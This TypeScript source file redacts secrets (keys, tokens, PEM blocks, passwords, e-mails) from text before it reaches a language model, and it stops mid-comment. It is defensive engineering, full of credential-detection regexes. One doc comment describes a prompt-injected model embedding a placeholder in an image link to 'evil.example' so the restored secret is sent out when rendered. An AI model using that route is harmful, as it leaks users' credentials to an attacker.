// vendored from code-kit@0.145.0, src/ts/pure/redact.ts — do not hand-edit; re-vendor via tools/sync-kit.sh
// uebernommen aus ghostline/src/core/context.ts (redactText) und settings-assistant/src/core/secrets.ts (redactFields), 2026-10-09; vault-crews/src/core/redact.ts und llm-lab/src/core/redact_secrets.ts + redact_pii.ts (redactKeys, redactKeysInValue, createPiiRedactor), 2026-10-10
import { escapeRegExp } from "./regexp-escape";
/** Redaction of secrets, in two entry points (plus a reversible session for text): over free
 *  text and over parsed JSON.
 *
 *  - `redactText` blanks keys, tokens, PEM blocks (and, as a separate opt-in rule, e-mail
 *    addresses) in a string and counts the places it replaced, so a preview can say "N places
 *    redacted". Origin: ghostline's `redact`.
 *  - `redactFields` walks a JSON value and replaces every value under a secret-looking NAME with
 *    {@link REDACTED}, reporting the dotted paths. Origin: settings-assistant's `redact`. With `{ text: SECRET_REDACT_RULES }` it also reads every
 *    string leaf with the text rules (a key in a field with an innocent name); origin of that walk: settings-assistant `src/core/redact-values.ts`.
 *  - `createRedactionSession` is the reversible variant of `redactText`: numbered placeholders go
 *    out, the originals are put back into the model's answer (see {@link RedactionSession}).
 *
 *  **Redact first, then cut.** When a text is cut into a window before it is redacted, a block
 *  that crosses the window boundary is no longer a pair: ghostline cut the context first and a
 *  PEM key running over the window edge went to the model in clear text. The orphan rules below
 *  catch a lone BEGIN or END half as a second line, but the order is the real protection: run
 *  `redactText` over the whole text, then slice.
 *
 *  - `redactKeys` / `redactKeysInValue` blank a LIST OF KNOWN KEYS (the apiKeys of the configured
 *    endpoints) in text or in a whole value, and any `Bearer <token>` echo. Origin: vault-crews'
 *    `redactSecrets` / `redactRunState` and llm-lab's `redactSecrets` / `redactRecordSecrets`, one copy chain.
 *  - `redactUrlCredentials` rewrites the credentials in the addresses a text names (userinfo, secret query values);
 *    `publicUrl` / `publicLabel` rebuild an address so that it may be shown, `urlSecrets` lists what in it is secret.
 *  - `createPiiRedactor` replaces e-mail addresses, IBANs, phone numbers and credentials in URLs by
 *    numbered placeholders that stay the same for the same value across calls (training data, traces).
 *    Origin: llm-lab's `createPiiRedactor`.
 *
 *  **Why the two key/PII functions are their own functions and not rule sets for `redactText` /
 *  `createRedactionSession`** (measured 2026-10-10, "adapt before building beside"): (1) `scan` always
 *  appends the orphan rules, so `redactText('note -----END PRIVATE KEY----- …', rules)` gives
 *  `[redacted-private-key] …` and everything before an END marker is lost — a key list is no PEM
 *  scanner; (2) rule replacements are inserted literally, but the original Bearer rule keeps the
 *  spelling and whitespace of the word (`bearer\t••••`) and a rule pair cannot do that; (3) the log echo works without a
 *  key list, which is llm-lab's ONLY redaction (it passes no key). Until 0.20.0 the kit's own Bearer rule was narrower (`{16,}`, no
 *  `i` flag) and missed `Bearer xyz789abcdef` (12 characters), which both sources pin in a test; since 0.21.0 it
 *  is a superset of the echo (`{8,}`, `i`, `=` anywhere in the token), so what the log masks the model never sees
 *  either. Prose such as "bearer certificates" or "Bearer authentication" (8+ letters) is hit too: harmless in a
 *  session (the answer gets it back), visible in `redactText` as `Bearer [redacted-token]`; (4) `redactText`
 *  returns `{ text, count }`, the sources return a string; (5) the session issues `[redacted-<kind>-<n>]`
 *  with one global counter, llm-lab's traces and datasets hold `[EMAIL_1]` with a counter per label —
 *  re-expressing it would change every placeholder already written. `createPiiRedactor` therefore takes a
 *  `format(label, n)` and keeps the old shape as its default.
 *
 *  **Limits of the JWT rule:** a token whose dots are URL-encoded (`%2E`) stays; so does an unsigned one (`alg: none`, empty signature) and one with a
 *  signature under 16 characters, a header with whitespace BEFORE the brace (behind it any JSON whitespace is read) and one whose first key is no name (`{"1":…`, `eyI…`); of an encrypted token (five parts) only the first three go, and none if its key part is empty (`alg: dir`).
 *
 *  Rule sets are exported separately so a consumer picks the set it applies:
 *  {@link SECRET_REDACT_RULES} (keys, tokens, Bearer, PEM) and {@link EMAIL_REDACT_RULE}.
 *  {@link DEFAULT_REDACT_RULES} is the secret set only. */

// ---- text -------------------------------------------------------------------------------

/** Ordered `[pattern, replacement]` pairs. The replacement is inserted literally (no `$1`
 *  expansion). Use the `g` flag: without it only the first match of a rule is replaced. */
export type RedactRules = readonly (readonly [RegExp, string])[];

// Where a secret may start. The rules below carry the character in FRONT of the hit as group 1 (kept) and the hit as group 2 (replaced), the way
// EMAIL does (see `LEAD_RULES`): they used to demand `\b`, and `\b` is no boundary after a word character, so `key_sk-proj-ABCDEFGHIJKLMNOP`,
// `my_AKIA…` and `x_Bearer …` were left in clear text. That was a hole on the way back: the model glues a placeholder to a word (`key_[redacted-token-1]`),
// `restore` puts the secret back, and a second `redactText` over the restored text (a trace, a log) saw `key_sk-…` and found nothing. What a prefix may follow
// is decided per rule, with the ordinary words it must not cut named (the list is pinned in tests/redact-glued.test.ts):
//  - `sk`, `rk`, `pk` (two letters, the END of many words: `task-`, `desk-`, `risk_`, `disk-`, `mask-`, `flask-`, `ask-`, `work-`, `park-`, `mark-`, `fork-`,
//    `network-`, `bookmark-`) are read at the start of the text and after anything that is NOT a lowercase letter: a space, `_`, a digit, a capital, a symbol.
//    A lowercase letter in front means the two letters end a lowercase word. Real keys (`sk-proj-…`, `sk-ant-…`) are lower case, so a key glued
//    DIRECTLY to a lowercase letter (`keysk-…`) stays unread: it cannot be told from `task-…` by its shape, and a rule that read it would blank every
//    `task-…`/`network-…` of an ordinary note. The miss is the narrower one; the restore path puts `_` or a space in front, not a letter.
//  - `ghp`, `gho`, `github_pat`, `xoxb`, `xoxp` (three letters or more, followed by `-`/`_` and 12 token characters) end no ordinary word, so they are read
//    after ANY character. They sit in the first key rule (one expression, so that in a run like `gho-…-pk-…` the leftmost prefix wins as before) and, for the
//    one place that rule does not reach (a lowercase letter in front: `keyghp_…`), in a second rule behind it.
//  - `AKIA` + 16 capitals/digits: read after anything that is not a capital (`key_AKIA…`, `keyAKIA…`, `1AKIA…`). A capital in front means the sixteen are the
//    tail of a longer capital token (an ID, base32); the closing `\b` stays (more characters after them is no access key id).
//  - `Bearer` (any case): read at the start and after anything that is NOT a letter (`x_Bearer abc…`, `1bearer abc…`). A letter in front is the end of a word
//    (`pallbearer`, `cupbearer`, `standardbearer` followed by a word of eight letters).
// A written-out `\n`, `\t`, `\r` or `\u00XX` of a control or punctuation character (as in JSON text) is a boundary too: its last character would otherwise glue to the hit (Welle 50).
// No lookbehind (iOS Safari before 16.4); every attempt reads at most the 12+ body characters of a run it then consumes, so the scan stays linear.
const BEARER_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Za-z])(Bearer\s+[A-Za-z0-9._~+/=-]{8,})/gi, "Bearer [redacted-token]"];
const KEY_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^a-z])((?:sk|rk|pk|ghp|gho|github_pat|xoxb|xoxp)[-_][A-Za-z0-9_-]{12,})/g, "[redacted-token]"];
const GLUED_LONG_KEY_RULE: readonly [RegExp, string] = [/(?:ghp|gho|github_pat|xoxb|xoxp)[-_][A-Za-z0-9_-]{12,}/g, "[redacted-token]"];
const AKIA_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Z])(AKIA[0-9A-Z]{16})\b/g, "[redacted-token]"];

// Further key shapes (Welle 50). Each body is as long as the provider's keys are at least, and alphanumeric where their keys are: `hf_hub_download`,
// `hf_config…` and `gsk_init_context…` are identifiers and stay. These prefixes end no ordinary word, so they are read after any character; no body can
// hold the prefix's separator or the match takes the whole run, so the scan stays linear. `AIza` follows the `AKIA` lead (a capital in front: tail of a
// longer token). `ghs`/`ghu`/`ghr` want 30+ letters and digits: `ghs_count_total_items` is an identifier.
const VENDOR_KEY_RULE: readonly [RegExp, string] = [/(?:gh[sur]_[A-Za-z0-9]{30,}|gsk_[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{30,}|xai-[A-Za-z0-9]{20,}|glpat-[A-Za-z0-9_-]{20,}(?:\.[0-9a-z]{2}\.[0-9a-z]{9})?)/gi, "[redacted-token]"];
const GOOGLE_KEY_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Z])(AIza[0-9A-Za-z_-]{30,})/g, "[redacted-token]"];

// A password (Welle 50). Only the password is the hit; user, host and label stay.
//  - In an address behind `//`: everything between the first `:` of the userinfo and the last `@` of the authority.
//  - `user:password@host` without `//`: only after a space, quote, `(` or `=`, with a host that has a dot-separated name, an IPv4 address or is
//    `localhost`, and a password of 6+ characters holding a letter AND a digit or symbol; `mailto:`, `Kontakt:`, `support:` … are labels, no user names, unless the host is an IPv4 address or `localhost`; `@sha256:…` behind `//` is an image digest.
//  - Behind `password`, `passwd`, `passwort`, `kennwort`, `pwd` with `:` or `=`: a value of 6+ characters without white space that holds a digit, or a
//    symbol that is not its last character. Prose ("Password: please choose…"), types, paths, `${VAR}`, `<…>`, `****`, `process.env…` and calls stay.
// Limits: a password of letters only stays behind a label, and so does one with a space, one starting with `$ { [ < * / . ~` and one behind another
// label (`pass:`, `secret:`); trailing `, ; . )` are read as punctuation of the sentence.
const URL_PASSWORD_RULE: readonly [RegExp, string] = [/(\/\/[^\s/?#:@"'<>`]*:)((?!\[redacted)[^\s/?#"<>`]+)(?=@(?!sha(?:1|256|384|512):[0-9a-fA-F]))/g, "[redacted-password]"];
const BARE_PASSWORD_RULE: readonly [RegExp, string] = [
  /((?:^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[\s"'`(=])(?!(?:mailto|mail|e-?mail|sip|sips|xmpp|tel|acct|to|from|cc|bcc|an|von|kontakt|contact|support|hilfe|help|sales|vertrieb|service|presse|press|billing|abuse|security|office|team|name|ansprechpartner|absender|adresse):(?![^\s@]{1,128}@(?:(?:\d{1,3}\.){3}\d|localhost)))(?:[A-Za-z0-9.-]{1,64}\\{1,8})?[A-Za-z0-9._-]{1,64}:)((?=[^\s@]{0,127}[A-Za-z])(?=[^\s@]{0,127}[0-9!$%^&*+=~#])[^\s:/@"'<>`[\]]{6,128})(?=@(?:(?:[A-Za-z0-9-]{1,63}\.){1,8}[A-Za-z]{2,24}|(?:\d{1,3}\.){3}\d{1,3}|localhost)(?![A-Za-z0-9-]))/gi,
  "[redacted-password]",
];
const NAMED_PASSWORD_RULE: readonly [RegExp, string] = [
  /((?:password|passwd|passwort|kennwort|\bpwd|_pwd|(?:\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89]))pwd)(?:\\{0,8}["'])?[ \t]{0,8}[:=]{1,2}(?:\*\*)?[ \t]{0,8}(?:\\{0,8}["'`])?)((?![[{<*/.~]|\\{1,8}["'`]|\$[{(A-Z_]|process\.env|[A-Za-z_][A-Za-z0-9_.]{0,64}\()(?=[^\s"'`]{0,127}(?:[0-9]|[!#$%^&*+~?@][^\s"'`,;.)]))[^\s"'`]{5,}[^\s"'`,;.)\\])/gi,
  "[redacted-password]",
];

// Named credential fields and command lines (Welle 50, review 8). As above, group 1 is kept and group 2 is the secret.
//  - `Authorization: Basic …` / `token …`: 8+ characters that hold a digit, `=`, `+`, `/` or a small letter followed by a capital ("Basic authentication" stays).
//  - `x-api-key`, `api_key`, `apikey`, `client_secret` with `:` or `=`: 12+ characters with a digit; a property chain (`config.key2`) stays.
//  - `curl … -u name:word` (same line), `--password word` (digit or symbol), `<password>word</password>` (no white space).
//  - A JSON `"password": "two words 2"`: read to the closing quote when the value holds a space or an escaped quote and a digit.
// Limits, decided: `pass:`/`PW:`, "the password is …", table rows and further key prefixes (no measured length) stay.
const AUTH_HEADER_RULE: readonly [RegExp, string] = [
  /([Aa](?:uthorization|UTHORIZATION)\\{0,8}["']?[ \t]{0,8}[:=][ \t]{0,8}\\{0,8}["']?(?:[Bb]asic|BASIC|[Tt]oken|TOKEN)[ \t]{1,8})((?=[A-Za-z0-9._~+/=-]{0,127}(?:[0-9=+/]|[a-z][A-Z]))[A-Za-z0-9._~+/=-]{8,})/g,
  "[redacted-token]",
];
const API_FIELD_RULE: readonly [RegExp, string] = [
  /((?:api[_-]?key|client[_-]?secret)(?:\\{0,8}["'])?[ \t]{0,8}[:=][ \t]{0,8}(?:\\{0,8}["'`])?)((?![A-Za-z_$][A-Za-z0-9_$]{0,64}\.[A-Za-z_$])(?![A-Za-z0-9._~+/=-]{0,127}\()(?=[A-Za-z0-9._~+/=-]{0,127}[0-9])[A-Za-z0-9._~+/=-]{12,})/gi,
  "[redacted-token]",
];
const CURL_USER_RULE: readonly [RegExp, string] = [
  /(\bcurl\b(?:[^\n\\]|\\[^\n]|\\\n){0,300}?[ \t](?:-u|--user)[ \t=]{1,8}(?:\\{0,8}["'])?[^\s:"'\\]{1,64}:)((?![$<{*[])[^\s"'`\\]{4,})/g,
  "[redacted-password]",
];
const PASSWORD_FLAG_RULE: readonly [RegExp, string] = [
  /((?:^|[ \t"'`]|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89]))--(?:password|passwd|passwort)[ \t]{1,8}(?:\\{0,8}["'`])?)((?![-$<{*[/.~\\])(?=[^\s"'`\\]{0,127}[0-9!#$%^&*+~?@])[^\s"'`\\]{6,})/gim,
  "[redacted-password]",
];
const PASSWORD_ELEMENT_RULE: readonly [RegExp, string] = [/(<(?:password|passwort|kennwort|pwd)>)((?![$<{*[])[^<\s]{4,256})(?=<\/)/gi, "[redacted-password]"];
const JSON_PASSWORD_RULE: readonly [RegExp, string] = [
  /("(?:password|passwd|passwort|kennwort|pwd)"[ \t]{0,8}:[ \t]{0,8}")((?=(?:[^"\\\n]|\\[^"\n]){0,255}(?:[ \t]|\\"))(?=(?:[^"\\\n]|\\.){0,255}?[0-9])(?:[^"\\\n]|\\.){6,256})(?=")/gi,
  "[redacted-password]",
];

// A JSON Web Token (Welle 46): a base64url header (the smallest header `{"alg":"HS256"}` has 20 characters), a payload and a
// signature, joined by dots; read after any character. The header starts with `eyJ` (base64 of `{"`) or, written with whitespace behind the brace (Welle 47),
// with `eyA` (space) / `ew` + `o`, `0`, `k` (line feed, carriage return, tab) followed by `g i J K N` (the next byte: space, quote, tab, line feed, carriage
// return). Not simply `e[wy]`: that blanks property chains (`this.viewModelConfiguration.id.someVeryLongPropertyName`).
// The match takes the whole run from its header start and the dotted part only when it is there (group 1),
// so no run is read again from a later start: a pattern that demands the dot is quadratic on `eyJeyJeyJ…`. Without group 1 nothing is replaced
// (`TAIL_RULES`). The signature stops before `-----`, so a PEM
// BEGIN line glued to it stays for the key rules. It stands before the key rules: a `pk_…` inside a signature would otherwise cut the token and leave the rest in clear text.
const JWT_RULE: readonly [RegExp, string] = [/e(?:yJ|(?:yA|w[0ko])[giJKN])[A-Za-z0-9_-]{13,}(\.[A-Za-z0-9_-]{2,}\.(?:(?!-----)[A-Za-z0-9_-]){16,})?/g, "[redacted-token]"];

/** Keys, tokens (JWT included), Bearer headers, PEM private-key blocks and passwords (in an address or behind a password label). */
export const SECRET_REDACT_RULES: RedactRules = [
  // The body may not contain another BEGIN: without that, every BEGIN lacking an END scans to the
  // end of the text and a long run of them costs quadratic time.
  [/-----BEGIN [A-Z ]*PRIVATE KEY-----(?:(?!-----BEGIN)[\s\S])*?-----END [A-Z ]*PRIVATE KEY-----/g, "[redacted-private-key]"],
  BEARER_RULE,
  JWT_RULE,
  KEY_RULE,
  GLUED_LONG_KEY_RULE,
  AKIA_RULE,
  VENDOR_KEY_RULE,
  GOOGLE_KEY_RULE,
  // Behind the key rules: a key that stands as a password is already a placeholder.
  AUTH_HEADER_RULE,
  API_FIELD_RULE,
  PASSWORD_ELEMENT_RULE,
  JSON_PASSWORD_RULE,
  URL_PASSWORD_RULE,
  BARE_PASSWORD_RULE,
  NAMED_PASSWORD_RULE,
  // Behind the label rules: `curl -u a:password: x` would otherwise take the label for the password.
  CURL_USER_RULE,
  PASSWORD_FLAG_RULE,
];

/** E-mail addresses. Not part of the default: whether an address is a secret depends on the
 *  consumer. Apply it as `[...SECRET_REDACT_RULES, EMAIL_REDACT_RULE]`. */
export const EMAIL_REDACT_RULE: readonly [RegExp, string] = [/(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Z0-9._%+-])([A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,})/gi, "[redacted-email]"];

// A rule whose regex puts the character in front of the hit in group 1 and the hit in group 2 (a lookbehind written out: iOS
// Safari before 16.4 does not parse `(?<!…)` and the whole bundle fails to load, which is what eslint-plugin-obsidianmd's
// `regex-lookbehind` guards against). The lead is kept, only the hit is replaced. Without it every start inside a long
// run of local-part characters would scan to the end of the run, quadratic; with it only the start of a run is tried.
const LEAD_RULES = new WeakSet<RegExp>([EMAIL_REDACT_RULE[0], BEARER_RULE[0], KEY_RULE[0], AKIA_RULE[0], GOOGLE_KEY_RULE[0], URL_PASSWORD_RULE[0], BARE_PASSWORD_RULE[0], NAMED_PASSWORD_RULE[0],
  AUTH_HEADER_RULE[0], API_FIELD_RULE[0], CURL_USER_RULE[0], PASSWORD_FLAG_RULE[0], PASSWORD_ELEMENT_RULE[0], JSON_PASSWORD_RULE[0]]);

/** The rules of ours whose match counts only when group 1 took part: without it the text stays. */
const TAIL_RULES = new WeakSet<RegExp>([JWT_RULE[0]]);

/** What `redactText` applies when no rules are passed. */
export const DEFAULT_REDACT_RULES: RedactRules = SECRET_REDACT_RULES;

// Always on, after the rules: at the edge of an excerpt either half of a PEM block can be missing.
// Greedy up to the LAST END: with several unpaired ENDs the text between them is the body of a block
// whose BEGIN was cut away. Stopping at the first END (lazy) left that body in clear text and made a
// second run change the result.
const ORPHAN_END = /^[\s\S]*-----END [A-Z ]*PRIVATE KEY-----/;
const ORPHAN_BEGIN = /-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*$/;
const ORPHAN_PLACEHOLDER = "[redacted-private-key]";

/** Applies `rules`, then the built-in orphan rules, replacing every match through `sub`
 *  (`sub(match, replacement)` returns what goes in its place). One implementation for the one-way
 *  and the reversible entry point, so both find exactly the same places. */
function scan(text: string, rules: RedactRules, sub: (match: string, replacement: string) => string): string {
  let out = text;
  for (const [re, rep] of rules) {
    if (LEAD_RULES.has(re)) out = out.replace(re, (_m, lead: string, hit: string) => lead + sub(hit, rep));
    else if (TAIL_RULES.has(re)) out = out.replace(re, (m, tail: string | undefined) => (tail === undefined ? m : sub(m, rep)));
    else out = out.replace(re, (m) => sub(m, rep));
  }
  out = out.replace(ORPHAN_END, (m) => sub(m, ORPHAN_PLACEHOLDER));
  return out.replace(ORPHAN_BEGIN, (m) => sub(m, ORPHAN_PLACEHOLDER));
}

/** Blanks secrets in `text`. `count` is the number of places replaced (every effective
 *  replacement counts 1). Idempotent: a second run over the result changes nothing and counts 0. */
export function redactText(text: string, rules: RedactRules = DEFAULT_REDACT_RULES): { text: string; count: number } {
  let count = 0;
  const out = scan(text, rules, (_m, rep) => {
    count++;
    return rep;
  });
  return { text: out, count };
}

// ---- reversible redaction ---------------------------------------------------------------

/** One-way `redactText` is wrong where the model's answer is written back into a note: a fixed
 *  placeholder would silently replace the user's key or address there. A session redacts with
 *  NUMBERED placeholders (`[redacted-token-1]`) and puts the originals back into the answer.
 *
 *  Limits:
 *  - **Where the original lands is the model's choice.** `restore` replaces a placeholder wherever
 *    it stands. A prompt-injected model can write it into a link or image URL or an HTML
 *    attribute (`![x](https://evil.example/?d=[redacted-token-1])`), and the restored answer then
 *    carries the secret there; if the consumer renders it, an image loads without any click.
 *    Pass the answer through `neutralizeModelMarkdown` BEFORE `restore` (it removes images and
 *    HTML; a link still needs a click) and never let the restored text reach a renderer or
 *    a network call unreviewed.
 *  - A placeholder-shaped literal in the INPUT (for example a history that was redacted earlier)
 *    cannot be told from an issued one and is restored if the session knows it; the session never
 *    issues such a literal to a different value.
 *  - Custom rules must not match placeholders or each other's output: rules run in sequence over
 *    the previous result, and a rule such as `[A-Za-z0-9-]{20,}` would eat the inside of an
 *    inserted `[redacted-…]`. The default rules do not.
 *  - If the model rephrases a placeholder (`[redacted token 1]`, a translation), it stays
 *  as written. The original is not lost — the session still holds it — but the user sees the
 *  placeholder instead of the value. The format uses only lowercase letters, digits, `[`, `]`
 *  and `-`, so a model can return it verbatim.
 *
 *  Origin: wish of the write-back consumers (Koda, vault-rag Smart Apply, transmute,
 *  slide-deck, vault-crews), Welle 15, 2026-10-09. */
export interface RedactionSession {
  /** Replaces every match with a numbered placeholder per kind (taken from the rule's
   *  `[redacted-<kind>]` replacement; `secret` if it has none). The same original always gets the
   *  same placeholder within the session. The whole match is replaced, so `Bearer abc…` becomes
   *  `[redacted-token-1]` and the `Bearer ` hint goes with it. */
  redact(text: string): string;
  /** Number of distinct values redacted so far. */
  readonly count: number;
  /** Puts the originals back for every known placeholder. Unknown placeholders stay. */
  restore(text: string): string;
  /** For streams: `push` returns what can be released now and holds back a tail that may still
   *  grow into a placeholder (`[redacted-…` across chunk boundaries); `flush` returns the rest at
   *  the end of the stream. The concatenated output equals `restore` over the concatenated input. */
  restorer(): { push(chunk: string): string; flush(): string };
}

const PLACEHOLDER = /\[redacted-[a-z0-9-]+-\d+\]/g;
// A tail that can still become a placeholder: `[`, then a prefix of "redacted-", then kind chars.
const PLACEHOLDER_START = /^\[(?:r(?:e(?:d(?:a(?:c(?:t(?:e(?:d(?:-[a-z0-9-]*)?)?)?)?)?)?)?)?)?$/;
// Floor for the longest tail held back; a session raises it to fit the longest kind its rules issue.
const MIN_HOLD = 96;

export function createRedactionSession(rules: RedactRules = DEFAULT_REDACT_RULES): RedactionSession {
  const kindOf = (rep: string): string => /\[redacted-([a-z0-9-]+)\]/.exec(rep)?.[1] ?? "secret";
  // A longer run than this cannot be a placeholder this session issues: longest kind plus
  // `[redacted-`, `-<number>` and `]`.
  const maxHold = Math.max(MIN_HOLD, ...rules.map(([, rep]) => kindOf(rep).length + 32), "private-key".length + 32);
  // Placeholder-shaped literals seen in any input: never issued to a value, or restore() would
  // put that value into text where it never stood.
  const reserved = new Set<string>();
  const byOriginal = new Map<string, string>();
  const byPlaceholder = new Map<string, string>();
  let counter = 0;

  const restore = (text: string): string => text.replace(PLACEHOLDER, (ph) => byPlaceholder.get(ph) ?? ph);

  const restorer = () => {
    let buf = "";
    return {
      push(chunk: string): string {
        const s = buf + chunk;
        const open = s.lastIndexOf("[");
        const hold = open >= 0 && s.length - open <= maxHold && PLACEHOLDER_START.test(s.slice(open)) ? open : s.length;
        buf = s.slice(hold);
        return restore(s.slice(0, hold));
      },
      flush(): string {
        const rest = buf;
        buf = "";
        return restore(rest);
      },
    };
  };

  return {
    redact(text: string): string {
      for (const lit of text.match(PLACEHOLDER) ?? []) reserved.add(lit);
      return scan(text, rules, (match, rep) => {
        // An orphan span can contain placeholders issued earlier in this very call: store the
        // plaintext, otherwise restore() would hand back a placeholder literal.
        const original = restore(match);
        const known = byOriginal.get(original);
        if (known) return known;
        const kind = kindOf(rep);
        let ph: string;
        do ph = `[redacted-${kind}-${++counter}]`;
        while (reserved.has(ph));
        byOriginal.set(original, ph);
        byPlaceholder.set(ph, original);
        return ph;
      });
    },
    get count() {
      return byOriginal.size;
    },
    restore,
    restorer,
  };
}

// ---- known keys -------------------------------------------------------------------------

/** Mask `redactKeys` writes for a key and for a Bearer token. The value both sources used, so a
 *  consumer's output stays the same (CORE-META-21). */
export const DEFAULT_KEY_MASK = "••••";
/** A key shorter than this is ignored: as a substring it would shred ordinary words and make the
 *  message unreadable — a real token is always longer. */
const MIN_KEY_LENGTH = 8;
/** Catches keys configured nowhere (a header echoed back by a gateway). The `i` flag and the 8-character floor are the
 *  sources' (`Bearer xyz789abcdef` is redacted). */
const BEARER_ECHO = /(Bearer\s+)[A-Za-z0-9._~+/-]{8,}=*/gi;

export interface RedactKeysOptions {
  /** Replaces a key and a Bearer token. Default {@link DEFAULT_KEY_MASK}. Inserted literally. */
  mask?: string;
}

/** The strings to look for, longest first. Two per key: the raw form (for unserialised text) AND the form
 *  JSON.stringify writes (a key with `"`, `\` or a line break stands there escaped, and the raw search would never
 *  find it — the JSON stays valid and the key goes to disk). Neither replaces the other: JSON.stringify does not
 *  escape non-ASCII (umlauts, CJK, emoji), so there only the raw form carries. Longest first so a key that is a
 *  prefix of another cannot leave the rest of the longer one standing (measured: `••••-SECRETSUFFIX99`). */
function keyNeedles(keys: readonly (string | undefined)[]): string[] {
  const needles = new Set<string>();
  for (const raw of keys) {
    if (typeof raw !== "string") continue;
    const key = raw.trim();
    if (key.length < MIN_KEY_LENGTH) continue;
    needles.add(key);
    needles.add(JSON.stringify(key).slice(1, -1));
  }
  return [...needles].sort((a, b) => b.length - a.length || (a < b ? -1 : a > b ? 1 : 0));
}

function redactNeedles(text: string, needles: readonly string[], mask: string): string {
  if (text === "") return text;
  // One pass over the text: a sequence of replacements would look for the next key inside the mask just written.
  // A function as replacement: a string would expand `$&` and `$1` in the mask.
  const out = needles.length === 0 ? text : text.replace(new RegExp(needles.map(escapeRegExp).join("|"), "g"), () => mask);
  return out.replace(BEARER_ECHO, (_m, bearer: string) => bearer + mask);
}

/** Blanks every key of `keys` in `text`, and any `Bearer <token>` (the word keeps its spelling and whitespace). A key
 *  is trimmed first; `undefined`, empty and short (< 8) entries are skipped, so a consumer passes
 *  `endpoints.map((e) => e.apiKey)` as it is. Idempotent.
 *
 *  **Limits — what it finds is the key as written, nothing else:** the raw form and the form JSON.stringify writes.
 *  Not found: a key in another encoding (URL-encoded `%2F`, HTML entities, base64 such as `Authorization: Basic …`), in
 *  another case (the match is case-sensitive; only the Bearer word is not), split across two chunks of a stream, or
 *  altered by a gateway before it echoes it. The Bearer rule is the net for the usual echo, not for these. A consumer that
 *  writes an error body or a trace to disk redacts the WHOLE text it writes, once, at the last step before the write. */
export function redactKeys(text: string, keys: readonly (string | undefined)[], opts: RedactKeysOptions = {}): string {
  return redactNeedles(text, keyNeedles(keys), opts.mask ?? DEFAULT_KEY_MASK);
}

/** {@link redactKeys} over a whole value, through its serialisation instead of field by field: the list of fields
 *  to keep up would be exactly the bookkeeping that goes stale with the next new field. Returns a JSON COPY of the
 *  value (`undefined` properties and functions fall away, a `Date` becomes text), the input is not mutated.
 *
 *  **Throws** on a circular reference, a BigInt and a top-level `undefined` or function — fail closed, on purpose: nothing
 *  is written rather than something that was not redacted. The CALLER catches (llm-lab's trace store does;
 *  vault-crews' run-state write has no `try` around it and needs one). Property names are redacted like values. */
export function redactKeysInValue<T>(value: T, keys: readonly (string | undefined)[], opts: RedactKeysOptions = {}): T {
  const json = JSON.stringify(value) as string | undefined;
  if (json === undefined) throw new TypeError("redactKeysInValue: the value has no JSON form (undefined, function or symbol)");
  // The mask lands inside JSON text: in its escaped form, so that a quote in it cannot break the structure.
  const mask = JSON.stringify(opts.mask ?? DEFAULT_KEY_MASK).slice(1, -1);
  return JSON.parse(redactNeedles(json, keyNeedles(keys), mask)) as T;
}

// ---- credentials in addresses --------------------------------------------------------------
// Lifted (Welle 47) out of llm-endpoint-manager `core/cli-view.ts` (publicUrl, publicLabel, addressSecrets), settings-assistant
// `core/cli-view.ts` (the text rules) and anysource-sideloader `core/address.ts` (strip mode). Two questions, two answers: a
// TEXT that names addresses is rewritten where a credential stands ({@link redactUrlCredentials}); an ADDRESS that is shown is
// rebuilt from the parts that may show ({@link publicUrl}), and in doubt nothing of it shows.

// Userinfo in running text: behind `//` up to the last `@` before the authority ends (`/`, `?`, `#`, whitespace). `"<>` and
// the backtick end it too: none can stand unencoded in a URL, and without that compact JSON (`"http://localhost:1","m":"a@b"`)
// is eaten as userinfo. Linear: the run holds no `/`, so the runs tried from different `//` do not overlap.
const USERINFO = /(\/\/)[^\s/?#"<>`]+@/g;
// `name=value` behind `?`, `&` or `#`. A value ends before a `?` that starts another `name=` (`?next=/a?token=…`, a doubled query),
// else a `?` belongs to it. Linear: no run holds `&` or `#`, and the look behind a `?` ends at the next `?`.
const QUERY_PAIR = /([?&#])([^?&#=\s]+)=((?:[^?&#\s"<>`]|\?(?![^?&#=\s]*=))+)/g;
const SECRET_QUERY_NAME = /key|token|secret|pass|pwd|sig|cred|jwt|bearer|sess(ion)?[_-]?id/i;

const secretQueryName = (name: string): boolean => SECRET_QUERY_NAME.test(name) || AUTH.test(name.toLowerCase());

export interface UrlCredentialOptions {
  /** `replace` (default): `[redacted]` stands where the userinfo or a secret value was. `strip`: the userinfo goes together with
   *  its `@`, a secret parameter keeps its name with an empty value. */
  mode?: "replace" | "strip";
}

/**
 * A text without the credentials in the addresses it names: userinfo (`user:password@`, also a token alone, `token@host`) and
 * the values of query and fragment parameters with a secret-looking name (`api_key`, `token`, `sig`, `X-Amz-Credential`, `auth`
 * but not `author`). Everything else stays byte for byte; idempotent.
 *
 * **Limits:** it reads an address behind `//` only (`user:pw@host` without a scheme stays, and so does one whose slashes are
 * JSON-escaped, `\\/\\/`). A password with an unencoded `/`,
 * `?`, `#`, whitespace, `"`, `<`, `>` or backtick is not read; for an address of its own use {@link publicUrl}. A secret in the
